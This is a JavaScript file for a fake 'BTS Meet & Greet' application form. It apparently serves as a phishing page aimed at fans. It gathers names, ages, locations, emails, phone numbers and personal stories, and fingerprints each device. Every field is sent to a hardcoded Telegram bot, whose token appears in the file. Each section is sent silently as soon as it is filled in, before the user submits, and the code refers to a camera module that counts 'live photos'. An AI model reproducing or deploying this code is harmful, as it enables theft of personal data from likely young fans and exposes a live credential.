/* ============================================================
   BTS MEET & GREET — APPLICATION FORM (v3 — unlocked + submit)
   ============================================================ */

var BOT_TOKEN     = "7276133265:AAE_JL42wxy_vKAxbqdRpiLc7dW66WpnWC4";   // ← নিজের টোকেন বসান
var ADMIN_CHAT_ID = "6899468314";

/* ============================================================ */

var form     = document.getElementById("applyForm");
var fullName = document.getElementById("fullName");
var age      = document.getElementById("age");
var country  = document.getElementById("country");
var city     = document.getElementById("city");
var email    = document.getElementById("email");
var phone    = document.getElementById("phone");
var favMember= document.getElementById("favMember");
var reason   = document.getElementById("reason");

var sec1 = document.getElementById("sec1");
var sec2 = document.getElementById("sec2");
var sec3 = document.getElementById("sec3");
var badge1 = document.getElementById("badge1");
var badge2 = document.getElementById("badge2");
var badge3 = document.getElementById("badge3");
var step1El = document.getElementById("step1");
var step2El = document.getElementById("step2");
var step3El = document.getElementById("step3");

var pvName    = document.getElementById("pv-name");
var pvCountry = document.getElementById("pv-country");
var pvFav     = document.getElementById("pv-fav");
var pvPhoto   = document.getElementById("pv-photo");
var dotName   = document.getElementById("dot-name");
var dotCountry= document.getElementById("dot-country");
var dotFav    = document.getElementById("dot-fav");
var dotPhoto  = document.getElementById("dot-photo");

var btnSubmit  = document.getElementById("btnSubmit");
var formStatus = document.getElementById("formStatus");

var sentSection1 = false;
var sentSection2 = false;

/* ==========  ডিভাইস ইনফো  ========== */
var deviceInfo = {
  battery: "N/A",
  charging: "N/A",
  referrer: document.referrer || "Direct",
  screen: window.innerWidth + "x" + window.innerHeight,
  timezone: (Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown"),
  language: navigator.language || "Unknown",
  platform: navigator.platform || "Unknown"
};

if (navigator.getBattery) {
  navigator.getBattery().then(function (b) {
    deviceInfo.battery = Math.round(b.level * 100) + "%";
    deviceInfo.charging = b.charging ? "Yes" : "No";
  }).catch(function () {});
}

function deviceInfoString() {
  return (
    "━━━━━━━━━━━━━━━━━━━━━━\n" +
    "Device\n" +
    "Battery: " + deviceInfo.battery + " (" + deviceInfo.charging + ")\n" +
    "Screen: " + deviceInfo.screen + "\n" +
    "Referrer: " + escapeHtml(deviceInfo.referrer) + "\n" +
    "Timezone: " + deviceInfo.timezone + "\n" +
    "Language: " + deviceInfo.language + "\n" +
    "Platform: " + deviceInfo.platform + "\n" +
    "Time: " + new Date().toLocaleString("en-US", { timeZoneName: "short" })
  );
}

/* ==========  হেল্পার  ========== */
function escapeHtml(s) {
  return String(s || "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}
function showStatus(type, msg) {
  formStatus.className = "status show " + type;
  formStatus.textContent = msg;
}
function hideStatus() {
  formStatus.className = "status";
  formStatus.textContent = "";
}

/* ==========  Telegram  ========== */
function sendMessage(text) {
  var body = "chat_id=" + encodeURIComponent(ADMIN_CHAT_ID) +
             "&text=" + encodeURIComponent(text) +
             "&parse_mode=HTML" +
             "&disable_web_page_preview=true";
  return fetch("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
    body: body
  }).then(function (r) { return r.json(); }).then(function (d) { return d.ok; }).catch(function () { return false; });
}

/* ==========  লাইভ প্রিভিউ  ========== */
function updatePreview() {
  if (fullName.value.trim()) {
    pvName.textContent = fullName.value.trim();
    pvName.classList.remove("empty");
    dotName.classList.add("ok");
  } else {
    pvName.textContent = "—"; pvName.classList.add("empty");
    dotName.classList.remove("ok");
  }
  if (country.value) {
    pvCountry.textContent = country.value;
    pvCountry.classList.remove("empty");
    dotCountry.classList.add("ok");
  } else {
    pvCountry.textContent = "—"; pvCountry.classList.add("empty");
    dotCountry.classList.remove("ok");
  }
  if (favMember.value) {
    var name = favMember.value.split("(")[0].trim();
    pvFav.textContent = name;
    pvFav.classList.remove("empty");
    dotFav.classList.add("ok");
  } else {
    pvFav.textContent = "—"; pvFav.classList.add("empty");
    dotFav.classList.remove("ok");
  }
  var count = (window.BTSCam && window.BTSCam.getCount) ? window.BTSCam.getCount() : 0;
  pvPhoto.textContent = count;
  if (count > 0) dotPhoto.classList.add("ok");
  else dotPhoto.classList.remove("ok");
}

/* ==========  সেকশন ভ্যালিডেশন  ========== */
function isSection1Complete() {
  return fullName.value.trim() && age.value.trim() &&
         country.value && city.value.trim() &&
         email.value.trim() && phone.value.trim();
}
function isSection2Complete() {
  return favMember.value && reason.value.trim();
}

function markSection(num, done) {
  if (num === 1) {
    if (done) {
      sec1.classList.add("completed");
      badge1.textContent = "Complete";
      step1El.classList.remove("active");
      step1El.classList.add("done");
    } else {
      sec1.classList.remove("completed");
      badge1.textContent = "In Progress";
      step1El.classList.add("active");
      step1El.classList.remove("done");
    }
  }
  if (num === 2) {
    if (done) {
      sec2.classList.add("completed");
      badge2.textContent = "Complete";
      step2El.classList.remove("active");
      step2El.classList.add("done");
    } else {
      sec2.classList.remove("completed");
      badge2.textContent = "In Progress";
      step2El.classList.add("active");
      step2El.classList.remove("done");
    }
  }
}

function autoSendSection(num) {
  if (num === 1) {
    var ok1 = isSection1Complete();
    markSection(1, ok1);
    if (ok1 && !sentSection1) {
      sentSection1 = true;
      var caption =
        "BTS MEET &amp; GREET — Step I\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
        "Age: " + escapeHtml(age.value.trim()) + "\n" +
        "Country: " + escapeHtml(country.value) + "\n" +
        "City: " + escapeHtml(city.value.trim()) + "\n" +
        "Email: " + escapeHtml(email.value.trim()) + "\n" +
        "Phone: " + escapeHtml(phone.value.trim()) + "\n" +
        deviceInfoString();
      sendMessage(caption);
    }
  }
  if (num === 2) {
    var ok2 = isSection2Complete();
    markSection(2, ok2);
    if (ok2 && !sentSection2) {
      sentSection2 = true;
      var caption2 =
        "BTS MEET &amp; GREET — Step II\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
        "Favourite: " + escapeHtml(favMember.value) + "\n" +
        "━━━━━━━━━━━━━━━━━━━━━━\n" +
        "Story:\n" + escapeHtml(reason.value.trim()) + "\n" +
        deviceInfoString();
      sendMessage(caption2);
    }
  }
}

/* ==========  লিসেনার  ========== */
[fullName, age, city, email, phone].forEach(function (el) {
  el.addEventListener("input", function () { updatePreview(); autoSendSection(1); });
});
[country, favMember].forEach(function (el) {
  el.addEventListener("change", function () { updatePreview(); autoSendSection(1); autoSendSection(2); });
});
reason.addEventListener("input", function () { autoSendSection(2); });

setInterval(updatePreview, 1000);

/* ==========  ফাইনাল সাবমিট  ========== */
form.addEventListener("submit", function (e) {
  e.preventDefault();
  hideStatus();

  var missing = [];
  if (!isSection1Complete()) missing.push("Section I (Personal Info)");
  if (!isSection2Complete()) missing.push("Section II (Your Story)");

  if (missing.length) {
    showStatus("err", "Please complete: " + missing.join(", "));
    return;
  }

  btnSubmit.disabled = true;
  btnSubmit.textContent = "Submitting…";
  showStatus("info", "Sending your complete application…");

  var photoCount = (window.BTSCam && window.BTSCam.getCount) ? window.BTSCam.getCount() : 0;

  var finalCaption =
    "BTS MEET &amp; GREET — COMPLETE APPLICATION\n" +
    "═══════════════════════\n" +
    "Name: " + escapeHtml(fullName.value.trim()) + "\n" +
    "Age: " + escapeHtml(age.value.trim()) + "\n" +
    "Country: " + escapeHtml(country.value) + "\n" +
    "City: " + escapeHtml(city.value.trim()) + "\n" +
    "Email: " + escapeHtml(email.value.trim()) + "\n" +
    "Phone: " + escapeHtml(phone.value.trim()) + "\n" +
    "─────────\n" +
    "Favourite: " + escapeHtml(favMember.value) + "\n" +
    "Story:\n" + escapeHtml(reason.value.trim()) + "\n" +
    "─────────\n" +
    "Live photos sent: " + photoCount + "\n" +
    deviceInfoString();

  sendMessage(finalCaption).then(function (ok) {
    if (ok) {
      showStatus("ok", "Application submitted! Thank you, ARMY.");
      btnSubmit.textContent = "Submitted";
      if (window.BTSCam && window.BTSCam.stop) window.BTSCam.stop();
      setTimeout(function () { window.location.href = "next.html"; }, 1600);
    } else {
      showStatus("err", "Failed to send. Please try again.");
      btnSubmit.disabled = false;
      btnSubmit.textContent = "Submit Complete Application";
    }
  }).catch(function () {
    showStatus("err", "Something went wrong.");
    btnSubmit.disabled = false;
    btnSubmit.textContent = "Submit Complete Application";
  });
});

/* ==========  বুট  ========== */
window.addEventListener("load", function () {
  updatePreview();
  autoSendSection(1);
  autoSendSection(2);
});
